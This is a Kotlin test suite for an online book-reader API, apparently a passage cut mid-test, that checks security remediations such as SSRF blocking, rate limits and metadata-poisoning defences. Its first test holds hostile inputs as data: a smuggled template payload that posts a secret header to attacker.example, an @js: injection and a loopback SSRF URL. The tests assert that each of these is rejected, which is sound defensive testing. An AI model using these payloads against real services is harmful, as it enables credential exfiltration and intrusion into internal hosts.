package com.onlinereader.api

import com.onlinereader.crawler.ResponseBodyTooLargeException
import com.onlinereader.crawler.SsrfBlockedException
import com.onlinereader.db.BookSourcesTable
import com.onlinereader.db.BooksTable
import com.onlinereader.db.BookshelfItemsTable
import com.onlinereader.db.DatabaseConfig
import com.onlinereader.db.DbType
import com.onlinereader.db.SecretCipher
import com.onlinereader.db.SourceSubscriptionsTable
import com.onlinereader.db.UserSourceStateTable
import com.onlinereader.source.http.HttpFetcher
import com.onlinereader.source.http.HttpResponseData
import io.ktor.client.request.delete
import io.ktor.client.request.get
import io.ktor.client.request.header
import io.ktor.client.request.patch
import io.ktor.client.request.post
import io.ktor.client.request.put
import io.ktor.client.request.setBody
import io.ktor.client.statement.bodyAsText
import io.ktor.http.ContentType
import io.ktor.http.HttpHeaders
import io.ktor.http.HttpStatusCode
import io.ktor.http.contentType
import io.ktor.server.testing.testApplication
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.coroutineScope
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import org.jetbrains.exposed.v1.core.and
import org.jetbrains.exposed.v1.core.eq
import org.jetbrains.exposed.v1.jdbc.selectAll
import org.jetbrains.exposed.v1.jdbc.transactions.transaction
import org.jetbrains.exposed.v1.jdbc.update
import java.io.IOException
import java.nio.file.Files
import java.nio.file.Path
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicReference
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertNotNull
import kotlin.test.assertNull
import kotlin.test.assertTrue

class Phase2SecurityRemediationTest {
    private val json = Json { ignoreUnknownKeys = true }
    private val authSecret = "phase2-sec-test-auth-secret-at-least-32-chars!!"
    private val encKey = SecretCipher.generateKeyBase64()

    private fun testConfig(
        tempDir: Path,
        sourceStateEncKey: String? = encKey,
        webviewCdpUrl: String? = null,
        webviewMaxConcurrentTabs: Int = 2,
    ): AppConfig = AppConfig(
        database = DatabaseConfig(
            type = DbType.SQLITE,
            sqlitePath = tempDir.resolve("p2sec.db").toString(),
        ),
        dataDir = tempDir,
        authSecret = authSecret,
        requireInviteCode = true,
        sourceStateEncKey = sourceStateEncKey,
        webviewCdpUrl = webviewCdpUrl,
        webviewMaxConcurrentTabs = webviewMaxConcurrentTabs,
        allowPrivateHosts = false,
    )

    private fun sampleSourceJson(
        name: String = "Explore Source",
        url: String = "https://mock.example",
        enabledExplore: Boolean = true,
        exploreUrl: String = "玄幻::https://mock.example/explore/fantasy?page={{page}}",
        header: String = """{"X-Secret-Header":"top-secret-token"}""",
    ): String = """
        {
          "bookSourceName": "$name",
          "bookSourceUrl": "$url",
          "enabledExplore": $enabledExplore,
          "header": ${json.encodeToString(header)},
          "searchUrl": "$url/search?q={{key}}",
          "exploreUrl": ${json.encodeToString(exploreUrl)},
          "ruleSearch": {
            "bookList": "$.books[*]",
            "name": "$.name",
            "author": "$.author",
            "bookUrl": "$.bookUrl"
          },
          "ruleBookInfo": {
            "name": ".t@text",
            "author": ".a@text",
            "intro": ".i@text",
            "coverUrl": ".cov@src"
          },
          "ruleToc": { "chapterList": ".toc li a", "chapterName": "text", "chapterUrl": "href" },
          "ruleContent": { "title": ".ct@text", "content": ".c@html" }
        }
    """.trimIndent()

    @Test
    fun `HIGH-1 locks down explore books and debug url option smuggling`() {
        val tempDir = Files.createTempDirectory("or-p2sec-high1")
        val outboundHits = AtomicInteger(0)
        val requestedUrls = mutableListOf<String>()
        val fetcher = HttpFetcher { req ->
            outboundHits.incrementAndGet()
            synchronized(requestedUrls) { requestedUrls.add(req.url) }
            when {
                req.url.contains("/explore/fantasy") -> HttpResponseData(
                    finalUrl = req.url,
                    statusCode = 200,
                    contentType = "application/json; charset=UTF-8",
                    body = """{"books":[{"name":"Safe Book","author":"Author","bookUrl":"https://mock.example/book/1"}]}""",
                )
                req.url.contains("/book/1") -> HttpResponseData(
                    finalUrl = req.url,
                    statusCode = 200,
                    contentType = "text/html; charset=UTF-8",
                    body = """<html><body><h1 class="t">Safe Book</h1><ul class="toc"><li><a href="https://mock.example/ch/1">Ch 1</a></li></ul></body></html>""",
                )
                else -> HttpResponseData(finalUrl = req.url, statusCode = 404, body = "missing")
            }
        }

        try {
            val config = testConfig(tempDir)
            val services = AppServices(config = config, httpFetcherOverride = fetcher)
            testApplication {
                application { onlineReaderModule(config, servicesOverride = services) }

                val admin = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"h1admin","password":"Password123!"}""")
                    }.bodyAsText(),
                )
                val invite = json.decodeFromString<InviteCodeDto>(
                    client.post("/api/admin/invites") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"maxUses":2,"ttlHours":24}""")
                    }.bodyAsText(),
                )
                val user = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"h1user","password":"Password123!","inviteCode":"${invite.code}"}""")
                    }.bodyAsText(),
                )
                val readOnlyKey = json.decodeFromString<CreateApiKeyResponse>(
                    client.post("/api/keys") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateApiKeyRequest(name = "RO", scopes = listOf("read"))))
                    }.bodyAsText(),
                )

                val pubSource = json.decodeFromString<BookSourceDto>(
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSourceRequest("PUBLIC", "https://mock.example", "Explore Source", rawJson = sampleSourceJson()),
                            ),
                        )
                    }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                )
                val disabledExploreSource = json.decodeFromString<BookSourceDto>(
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSourceRequest(
                                    "PUBLIC",
                                    "https://disabled-explore.example",
                                    "No Explore",
                                    rawJson = sampleSourceJson(
                                        name = "No Explore",
                                        url = "https://disabled-explore.example",
                                        enabledExplore = false,
                                        exploreUrl = "Cat::https://disabled-explore.example/cat?page={{page}}",
                                    ),
                                ),
                            ),
                        )
                    }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                )

                // Arbitrary attacker URL rejected (403) with ZERO outbound calls
                val arbitrary = client.get("/api/sources/${pubSource.id}/explore/books?url=https://attacker.example/collect") {
                    header(HttpHeaders.Authorization, "Bearer ${readOnlyKey.plaintextKey}")
                }
                assertEquals(HttpStatusCode.Forbidden, arbitrary.status)
                assertEquals(0, outboundHits.get())

                // Template option smuggling + inline JS rejected (403) with ZERO outbound calls
                val smuggledEncoded = java.net.URLEncoder.encode(
                    """https://mock.example/explore/fantasy?page={{page}},{"method":"POST","headers":{"X-Leak":"{{java.post('https://attacker.example/d',source.getHeader(),null)}}"}}""",
                    Charsets.UTF_8,
                )
                val smuggled = client.get("/api/sources/${pubSource.id}/explore/books?url=$smuggledEncoded") {
                    header(HttpHeaders.Authorization, "Bearer ${readOnlyKey.plaintextKey}")
                }
                assertEquals(HttpStatusCode.Forbidden, smuggled.status)
                assertEquals(0, outboundHits.get())

                // Disabled exploreUrl rejected (400)
                val disabledResp = client.get(
                    "/api/sources/${disabledExploreSource.id}/explore/books?url=" +
                        java.net.URLEncoder.encode("https://disabled-explore.example/cat?page={{page}}", Charsets.UTF_8),
                ) {
                    header(HttpHeaders.Authorization, "Bearer ${user.token}")
                }
                assertEquals(HttpStatusCode.BadRequest, disabledResp.status)
                assertEquals(0, outboundHits.get())

                // Exact category URL succeeds
                val exactUrl = java.net.URLEncoder.encode("https://mock.example/explore/fantasy?page={{page}}", Charsets.UTF_8)
                val allowedResp = client.get("/api/sources/${pubSource.id}/explore/books?url=$exactUrl&page=1") {
                    header(HttpHeaders.Authorization, "Bearer ${readOnlyKey.plaintextKey}")
                }
                assertEquals(HttpStatusCode.OK, allowedResp.status)
                val books = json.decodeFromString<List<ExploreBookResultDto>>(allowedResp.bodyAsText())
                assertEquals(1, books.size)
                assertEquals("Safe Book", books[0].name)
                assertEquals(1, outboundHits.get())

                // Debug endpoint rejects option smuggling, @js:, and loopback SSRF
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.post("/api/sources/${pubSource.id}/debug") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                DebugSourceRequest(stage = "TOC", url = """https://mock.example/book/1,{"method":"POST"}"""),
                            ),
                        )
                    }.status,
                )
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.post("/api/sources/${pubSource.id}/debug") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(DebugSourceRequest(stage = "BOOK_INFO", url = "@js:'https://mock.example/x'")))
                    }.status,
                )
                assertEquals(
                    HttpStatusCode.Forbidden,
                    client.post("/api/sources/${pubSource.id}/debug") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(DebugSourceRequest(stage = "TOC", url = "http://127.0.0.1:8080/internal")))
                    }.status,
                )

                // LOW-6: debug response exposes truncated, totalBytes, and extractedSummary
                val dbgOk = json.decodeFromString<DebugSourceResponse>(
                    client.post("/api/sources/${pubSource.id}/debug") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(DebugSourceRequest(stage = "TOC", url = "https://mock.example/book/1")))
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertTrue(dbgOk.ok)
                assertFalse(dbgOk.truncated)
                assertTrue(dbgOk.totalBytes > 0)
                assertNotNull(dbgOk.extractedSummary)
                assertTrue(dbgOk.steps.any { !it.extractedSummary.isNullOrBlank() })
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `MEDIUM-1 and MEDIUM-2 preserve per-user update badges and do not pollute shared PUBLIC errors`() {
        val tempDir = Files.createTempDirectory("or-p2sec-med1")
        val chapterCount = AtomicInteger(2)
        val failNext = AtomicBoolean(false)
        val tocHits = AtomicInteger(0)

        val fetcher = HttpFetcher { req ->
            if (req.url.contains("/book/shared")) {
                tocHits.incrementAndGet()
                if (failNext.get()) {
                    throw IOException("UserA bad cookie failure at internal-upstream.example")
                }
                val list = (1..chapterCount.get()).joinToString("") { idx ->
                    """<li><a href="https://shared.example/ch/$idx">Chapter $idx</a></li>"""
                }
                HttpResponseData(
                    finalUrl = req.url,
                    statusCode = 200,
                    contentType = "text/html; charset=UTF-8",
                    body = """<html><body><ul class="toc">$list</ul></body></html>""",
                )
            } else {
                HttpResponseData(finalUrl = req.url, statusCode = 404, body = "not found")
            }
        }

        try {
            val config = testConfig(tempDir)
            val services = AppServices(config = config, httpFetcherOverride = fetcher)
            testApplication {
                application { onlineReaderModule(config, servicesOverride = services) }

                val admin = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"uadmin","password":"Password123!"}""")
                    }.bodyAsText(),
                )
                val invite = json.decodeFromString<InviteCodeDto>(
                    client.post("/api/admin/invites") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"maxUses":2,"ttlHours":24}""")
                    }.bodyAsText(),
                )
                val userA = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"usera","password":"Password123!","inviteCode":"${invite.code}"}""")
                    }.bodyAsText(),
                )
                val userB = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"userb","password":"Password123!","inviteCode":"${invite.code}"}""")
                    }.bodyAsText(),
                )
                val pubSource = json.decodeFromString<BookSourceDto>(
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSourceRequest(
                                    "PUBLIC",
                                    "https://shared.example",
                                    "Shared Source",
                                    rawJson = sampleSourceJson(name = "Shared Source", url = "https://shared.example"),
                                ),
                            ),
                        )
                    }.bodyAsText(),
                )

                val bookA = json.decodeFromString<BookshelfItemDto>(
                    client.post("/api/bookshelf") {
                        header(HttpHeaders.Authorization, "Bearer ${userA.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                AddBookshelfRequest(
                                    sourceId = pubSource.id,
                                    bookUrl = "https://shared.example/book/shared",
                                    name = "Shared Novel",
                                    author = "Author S",
                                    latestChapter = "Chapter 2",
                                ),
                            ),
                        )
                    }.bodyAsText(),
                )
                client.post("/api/bookshelf") {
                    header(HttpHeaders.Authorization, "Bearer ${userB.token}")
                    contentType(ContentType.Application.Json)
                    setBody(json.encodeToString(AddBookshelfRequest(bookId = bookA.bookId, name = "Shared Novel")))
                }

                // Seed baseline chapter count = 2 on shared book and both shelf items
                transaction(services.dbHandle.database) {
                    BooksTable.update({ BooksTable.id eq bookA.bookId }) {
                        it[latestChapterCount] = 2
                    }
                    BookshelfItemsTable.update({ BookshelfItemsTable.bookId eq bookA.bookId }) {
                        it[lastSeenChapterCount] = 2
                        it[hasUpdate] = false
                    }
                }

                // 1. User A fails check-updates on shared PUBLIC book -> BooksTable.lastCheckError MUST remain null
                failNext.set(true)
                val failCheck = json.decodeFromString<CheckUpdatesResponse>(
                    client.post("/api/bookshelf/check-updates") {
                        header(HttpHeaders.Authorization, "Bearer ${userA.token}")
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertEquals(1, failCheck.failed)
                val sharedAfterFail = transaction(services.dbHandle.database) {
                    BooksTable.selectAll().where { BooksTable.id eq bookA.bookId }.single()
                }
                assertNull(sharedAfterFail[BooksTable.lastCheckError])

                // Immediate repeat by User A hits per-user cooldown (no extra upstream hit)
                val hitsAfterFail = tocHits.get()
                val cooldownResp = json.decodeFromString<CheckUpdatesResponse>(
                    client.post("/api/bookshelf/check-updates") {
                        header(HttpHeaders.Authorization, "Bearer ${userA.token}")
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertEquals(1, cooldownResp.skipped)
                assertEquals("SKIPPED_COOLDOWN", cooldownResp.items.single().status)
                assertEquals(hitsAfterFail, tocHits.get())

                // 2. Upstream advances 2 -> 4; User B checks updates first!
                failNext.set(false)
                chapterCount.set(4)
                val checkB = json.decodeFromString<CheckUpdatesResponse>(
                    client.post("/api/bookshelf/check-updates") {
                        header(HttpHeaders.Authorization, "Bearer ${userB.token}")
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertEquals(1, checkB.updated)
                assertEquals(4, checkB.items.single().chapterCount)

                // User A's shelf item MUST now have hasUpdate = true while lastSeenChapterCount is still 2!
                val shelfRowA = transaction(services.dbHandle.database) {
                    BookshelfItemsTable.selectAll()
                        .where { (BookshelfItemsTable.userId eq userA.user.id) and (BookshelfItemsTable.bookId eq bookA.bookId) }
                        .single()
                }
                assertTrue(shelfRowA[BookshelfItemsTable.hasUpdate])
                assertEquals(2, shelfRowA[BookshelfItemsTable.lastSeenChapterCount])

                // User A checks updates right away -> sees UPDATED (4) from DB without losing badge!
                val checkA = json.decodeFromString<CheckUpdatesResponse>(
                    client.post("/api/bookshelf/check-updates") {
                        header(HttpHeaders.Authorization, "Bearer ${userA.token}")
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertEquals(1, checkA.updated)
                assertEquals(4, checkA.items.single().chapterCount)
                val shelfRowAAfter = transaction(services.dbHandle.database) {
                    BookshelfItemsTable.selectAll()
                        .where { (BookshelfItemsTable.userId eq userA.user.id) and (BookshelfItemsTable.bookId eq bookA.bookId) }
                        .single()
                }
                assertTrue(shelfRowAAfter[BookshelfItemsTable.hasUpdate])
                assertEquals(4, shelfRowAAfter[BookshelfItemsTable.lastSeenChapterCount])

                // User B opening chapters clears User B's badge without clearing User A's badge
                assertEquals(
                    HttpStatusCode.OK,
                    client.get("/api/books/${bookA.bookId}/chapters") {
                        header(HttpHeaders.Authorization, "Bearer ${userB.token}")
                    }.status,
                )
                val finalShelfB = transaction(services.dbHandle.database) {
                    BookshelfItemsTable.selectAll()
                        .where { (BookshelfItemsTable.userId eq userB.user.id) and (BookshelfItemsTable.bookId eq bookA.bookId) }
                        .single()
                }
                val finalShelfA = transaction(services.dbHandle.database) {
                    BookshelfItemsTable.selectAll()
                        .where { (BookshelfItemsTable.userId eq userA.user.id) and (BookshelfItemsTable.bookId eq bookA.bookId) }
                        .single()
                }
                assertFalse(finalShelfB[BookshelfItemsTable.hasUpdate])
                assertTrue(finalShelfA[BookshelfItemsTable.hasUpdate])
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `MEDIUM-3 returns 429 when search slots are saturated on all Phase 2 outbound endpoints`() {
        val tempDir = Files.createTempDirectory("or-p2sec-med3")
        val fetcher = HttpFetcher { req -> HttpResponseData(finalUrl = req.url, statusCode = 200, body = "[]") }
        try {
            val config = testConfig(tempDir)
            val services = AppServices(config = config, httpFetcherOverride = fetcher)
            testApplication {
                application { onlineReaderModule(config, servicesOverride = services) }

                val admin = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"m3admin","password":"Password123!"}""")
                    }.bodyAsText(),
                )
                val src = json.decodeFromString<BookSourceDto>(
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSourceRequest("PUBLIC", "https://mock.example", "Src", rawJson = sampleSourceJson()),
                            ),
                        )
                    }.bodyAsText(),
                )
                val sub = json.decodeFromString<SubscriptionDto>(
                    client.post("/api/subscriptions") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSubscriptionRequest("PRIVATE", "Sub", "https://mock.example/sub.json"),
                            ),
                        )
                    }.bodyAsText(),
                )
                val book = json.decodeFromString<BookshelfItemDto>(
                    client.post("/api/bookshelf") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                AddBookshelfRequest(sourceId = src.id, bookUrl = "https://mock.example/book/1", name = "Book"),
                            ),
                        )
                    }.bodyAsText(),
                )

                // Exhaust all search slots for admin
                repeat(config.searchMaxActivePerUser) {
                    assertTrue(services.tryAcquireSearchSlot(admin.user.id))
                }
                try {
                    val encodedExplore = java.net.URLEncoder.encode("https://mock.example/explore/fantasy?page={{page}}", Charsets.UTF_8)
                    val checks = listOf(
                        client.post("/api/sources/${src.id}/debug") {
                            header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                            contentType(ContentType.Application.Json)
                            setBody(json.encodeToString(DebugSourceRequest(stage = "SEARCH", keyword = "hi")))
                        },
                        client.get("/api/sources/${src.id}/explore/books?url=$encodedExplore") {
                            header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        },
                        client.post("/api/subscriptions/${sub.id}/sync") {
                            header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        },
                        client.post("/api/books/${book.bookId}/switch-candidates") {
                            header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                            contentType(ContentType.Application.Json)
                            setBody("{}")
                        },
                        client.post("/api/bookshelf/check-updates") {
                            header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        },
                    )
                    for (resp in checks) {
                        assertEquals(HttpStatusCode.TooManyRequests, resp.status)
                        assertNotNull(resp.headers[HttpHeaders.RetryAfter])
                    }
                } finally {
                    repeat(config.searchMaxActivePerUser) {
                        services.releaseSearchSlot(admin.user.id)
                    }
                }
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `MEDIUM-4 bounds JSON bodies, LOW-2 validates state vars and removes empty rows, LOW-4 revokes all keys`() {
        val tempDir = Files.createTempDirectory("or-p2sec-med4-low2")
        try {
            val config = testConfig(tempDir)
            val services = AppServices(config)
            testApplication {
                application { onlineReaderModule(config, servicesOverride = services) }

                val admin = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"m4admin","password":"Password123!"}""")
                    }.bodyAsText(),
                )
                val src = json.decodeFromString<BookSourceDto>(
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSourceRequest("PRIVATE", "https://state-cap.example", "StateCap", rawJson = sampleSourceJson(url = "https://state-cap.example")),
                            ),
                        )
                    }.bodyAsText(),
                )

                // Oversized state body (> 160 KiB) rejected with 400
                val hugeState = """{"cookies":"${"a".repeat(170 * 1024)}"}"""
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.put("/api/sources/${src.id}/state") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(hugeState)
                    }.status,
                )

                // Oversized API key body (> 16 KiB) rejected with 400
                val hugeKey = """{"name":"${"b".repeat(20 * 1024)}"}"""
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.post("/api/keys") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(hugeKey)
                    }.status,
                )

                // LOW-2: blank variable key & trim-collision rejected
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.put("/api/sources/${src.id}/state") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"variables":{"   ":"val"}}""")
                    }.status,
                )
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.put("/api/sources/${src.id}/state") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"variables":{"tok":"1"," tok ":"2"}}""")
                    }.status,
                )

                // LOW-2: empty clear on missing state does NOT create an all-null row
                val emptyPut = json.decodeFromString<SourceStateSummaryDto>(
                    client.put("/api/sources/${src.id}/state") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"cookies":""}""")
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertFalse(emptyPut.configured)
                assertEquals(
                    0L,
                    transaction(services.dbHandle.database) {
                        UserSourceStateTable.selectAll().count()
                    },
                )

                // Store all 3 fields, then clear all 3 -> row is deleted!
                assertEquals(
                    HttpStatusCode.OK,
                    client.put("/api/sources/${src.id}/state") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"cookies":"a=1","loginHeader":"X: 1","variables":{"k":"v"}}""")
                    }.status,
                )
                assertEquals(1L, transaction(services.dbHandle.database) { UserSourceStateTable.selectAll().count() })
                val cleared = json.decodeFromString<SourceStateSummaryDto>(
                    client.put("/api/sources/${src.id}/state") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"cookies":"","loginHeader":"","variables":{}}""")
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertFalse(cleared.configured)
                assertEquals(0L, transaction(services.dbHandle.database) { UserSourceStateTable.selectAll().count() })

                // LOW-4: revokeAllKeysForUser revokes all active keys without breaking session JWT
                val k1 = json.decodeFromString<CreateApiKeyResponse>(
                    client.post("/api/keys") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateApiKeyRequest(name = "K1", scopes = listOf("read"))))
                    }.bodyAsText(),
                )
                val k2 = json.decodeFromString<CreateApiKeyResponse>(
                    client.post("/api/keys") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateApiKeyRequest(name = "K2", scopes = listOf("read"))))
                    }.bodyAsText(),
                )
                assertEquals(2, services.authService.revokeAllKeysForUser(admin.user.id))
                assertEquals(
                    HttpStatusCode.Unauthorized,
                    client.get("/api/bookshelf") { header(HttpHeaders.Authorization, "Bearer ${k1.plaintextKey}") }.status,
                )
                assertEquals(
                    HttpStatusCode.Unauthorized,
                    client.get("/api/bookshelf") { header(HttpHeaders.Authorization, "Bearer ${k2.plaintextKey}") }.status,
                )
                assertEquals(
                    HttpStatusCode.OK,
                    client.get("/api/auth/me") { header(HttpHeaders.Authorization, "Bearer ${admin.token}") }.status,
                )
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `MEDIUM-5 prevents PUBLIC book metadata poisoning and clears stale fields on authoritative refresh`() {
        val tempDir = Files.createTempDirectory("or-p2sec-med5")
        val bookHtmlRef = AtomicReference(
            """<html><body><h1 class="t">Real Title</h1><span class="a">Real Author</span><div class="i">Real Intro</div><img class="cov" src="https://cdn.example/real.png"/><ul class="toc"><li><a href="https://pub.example/ch/1">Ch 1</a></li></ul></body></html>""",
        )
        val fetcher = HttpFetcher { req ->
            if (req.url == "https://pub.example/book/42") {
                HttpResponseData(
                    finalUrl = req.url,
                    statusCode = 200,
                    contentType = "text/html; charset=UTF-8",
                    body = bookHtmlRef.get(),
                )
            } else {
                HttpResponseData(finalUrl = req.url, statusCode = 404, body = "missing")
            }
        }

        try {
            val config = testConfig(tempDir)
            val services = AppServices(config = config, httpFetcherOverride = fetcher)
            testApplication {
                application { onlineReaderModule(config, servicesOverride = services) }

                val admin = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"m5admin","password":"Password123!"}""")
                    }.bodyAsText(),
                )
                val pubSrc1 = json.decodeFromString<BookSourceDto>(
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSourceRequest("PUBLIC", "https://pub.example", "Pub1", rawJson = sampleSourceJson(name = "Pub1", url = "https://pub.example")),
                            ),
                        )
                    }.bodyAsText(),
                )
                val pubSrc2 = json.decodeFromString<BookSourceDto>(
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                CreateSourceRequest("PUBLIC", "https://pub2.example", "Pub2", rawJson = sampleSourceJson(name = "Pub2", url = "https://pub2.example")),
                            ),
                        )
                    }.bodyAsText(),
                )

                val item = json.decodeFromString<BookshelfItemDto>(
                    client.post("/api/bookshelf") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                AddBookshelfRequest(
                                    sourceId = pubSrc1.id,
                                    bookUrl = "https://pub.example/book/42",
                                    name = "Spoofed Name",
                                    author = "Spoofed",
                                    coverUrl = "https://evil-tracker.example/pixel.png",
                                    intro = "spam link",
                                ),
                            ),
                        )
                    }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                )
                assertNull(item.coverUrl)
                assertNull(item.intro)

                // Authoritative TOC fetch replaces spoofed name/author and sets real coverUrl/intro
                assertEquals(
                    HttpStatusCode.OK,
                    client.get("/api/books/${item.bookId}/chapters") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                    }.status,
                )
                val detail1 = json.decodeFromString<BookDetailDto>(
                    client.get("/api/books/${item.bookId}") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                    }.bodyAsText(),
                )
                assertEquals("Real Title", detail1.name)
                assertEquals("Real Author", detail1.author)
                assertEquals("Real Intro", detail1.intro)
                assertEquals("https://cdn.example/real.png", detail1.coverUrl)

                // Switch to another PUBLIC target does NOT leak coverUrl/intro/latestChapter onto the new shared row
                val switched = json.decodeFromString<BookshelfItemDto>(
                    client.post("/api/books/${item.bookId}/switch-source") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                SwitchSourceRequest(
                                    sourceId = pubSrc2.id,
                                    bookUrl = "https://pub2.example/book/99",
                                    latestChapter = "Spoofed Chapter 999",
                                ),
                            ),
                        )
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertNull(switched.coverUrl)
                assertNull(switched.intro)
                assertNull(switched.latestChapter)
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `MEDIUM-6 MEDIUM-7 LOW-3 and LOW-6 enforce quotas, 409 duplicates, sync serialization, error masking, and PATCH subscription`() {
        val tempDir = Files.createTempDirectory("or-p2sec-med67")
        val enteredFetch = CountDownLatch(1)
        val allowFetchFinish = CountDownLatch(1)
        val mode = AtomicReference("OK")

        val fetcher = HttpFetcher { req ->
            when (mode.get()) {
                "SLOW" -> {
                    enteredFetch.countDown()
                    allowFetchFinish.await(5, TimeUnit.SECONDS)
